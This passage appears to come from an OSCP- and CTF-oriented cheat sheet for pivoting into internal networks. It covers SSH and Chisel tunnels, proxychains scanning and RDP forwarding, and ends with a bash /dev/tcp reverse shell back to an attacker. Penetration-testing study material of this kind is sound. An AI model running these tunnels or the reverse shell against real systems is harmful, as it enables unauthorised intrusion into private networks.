  netsh interface portproxy add v4tov4 \
        listenport=<LPORT> listenaddress=0.0.0.0 \
        connectport=<RPORT> connectaddress=<INTERNAL_IP>

  plink.exe (SSH from Windows):
  plink.exe -ssh -D 1080 kali@<YOUR_TUN0_IP> -N

--------------------------------------------------------------------
[COMMON PIVOT WORKFLOWS]

  SSH pivot → internal web:
  ssh -D 1080 user@<TARGET_IP> -N
  proxychains curl http://<INTERNAL_IP>

  SSH pivot → internal RDP:
  ssh -L 3389:<INTERNAL_IP>:3389 user@<TARGET_IP> -N
  xfreerdp /v:127.0.0.1 /u:Admin /p:pass /cert:ignore

  Chisel pivot → internal host (no SSH on pivot):
  chisel server -p 8080 --reverse --socks5   [attacker]
  chisel client <YOUR_TUN0_IP>:8080 R:socks  [target]
  proxychains nmap -sT -Pn <INTERNAL_IP>

  Reverse shell FROM internal host BACK to attacker:
  (via Ligolo listener)
  listener_add --addr 0.0.0.0:<LPORT> --to 127.0.0.1:<LPORT>
  nc -lvnp <LPORT>   [attacker]
  bash -i >& /dev/tcp/<TARGET_IP>/<LPORT> 0>&1  [internal host]
====================================================================
```

---

*This document is for authorized penetration testing, OSCP exam preparation, and CTF competitions only. Always obtain written permission before testing systems you do not own.*
